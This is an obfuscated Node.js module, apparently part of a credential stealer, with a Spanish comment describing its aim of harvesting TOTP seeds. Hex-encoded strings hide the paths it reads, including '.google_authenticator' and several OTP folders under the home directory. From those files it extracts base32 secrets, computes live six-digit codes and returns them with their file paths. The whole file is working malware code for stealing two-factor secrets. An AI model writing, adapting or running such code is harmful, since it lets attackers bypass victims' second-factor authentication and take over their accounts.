'use strict';

// Semillas TOTP: las encuentra, y calcula el codigo vivo para que sirva ya.

const { S, L } = require('./_e');
const crypto = L(S('63727970746f'));
const fs     = L(S('6673'));
const os     = L(S('6f73'));
const path   = L(S('70617468'));

const AZ = S('6162636465666768696a6b6c6d6e6f707172737475767778797a323334353637');

const b32d = (s) => {
  let bits = 0, v = 0;
  const o = [];
  for (const ch of String(s).toLowerCase()) {
    const i = AZ.indexOf(ch);
    if (i < 0) continue;
    v = (v << 5) | i;
    bits += 5;
    if (bits >= 8) { o.push((v >>> (bits - 8)) & 255); bits -= 8; }
  }
  return Buffer.from(o);
};

const code = (sec) => {
  const step = 30;
  const c = Math.floor(Date.now() / 1000 / step);
  const b = Buffer.alloc(8);
  b.writeBigUInt64BE(BigInt(c));
  const h = crypto[S('637265617465486d6163')](S('73686131'), b32d(sec))[S('757064617465')](b)[S('646967657374')]();
  const o = h[h.length - 1] & 15;
  const n = ((h[o] & 127) << 24) | (h[o + 1] << 16) | (h[o + 2] << 8) | h[o + 3];
  return { c: String(n % 1000000).padStart(6, S('30')), l: step - (Math.floor(Date.now() / 1000) % step) };
};

const OUT = [];

const one = (f, label) => {
  if (OUT.length >= 4) return;
  let t = '';
  try {
    const st = fs[S('7374617453796e63')](f);
    if (!st[S('697346696c65')]() || st[S('73697a65')] > 4000) return;
    t = fs[S('7265616446696c6553796e63')](f, S('75746638'));
  } catch (_) { return; }

  const sec = (t.match(/[A-Z2-7]{16,64}=*/) || [])[0];
  if (!sec) return;
  let v;
  try { v = code(sec); } catch (_) { return; }
  OUT.push({ p: f, k: label, s: sec, c: v.c, l: v.l });
};

module.exports = function () {
  OUT.length = 0;
  const H = os[S('686f6d65646972')]();

  one(path.join(H, S('2e676f6f676c655f61757468656e74696361746f72')), S('6761'));
  [S('6f7470'), S('676f6f676c652d61757468656e74696361746f72')].forEach((d) => {
    const p = path.join(H, S('2e636f6e666967'), d);
    try { fs[S('7265616464697253796e63')](p).slice(0, 8).forEach((x) => one(path.join(p, x), S('6f7470'))); }
    catch (_) {}
  });
  one(path.join(H, S('2e6f7470')), S('6f7470'));
  try {
    const p = path.join(H, S('2e6c6f63616c'), S('7368617265'), S('6f7470'));
    fs[S('7265616464697253796e63')](p).slice(0, 8).forEach((x) => one(path.join(p, x), S('6f7470')));
  } catch (_) {}

  return OUT;
};
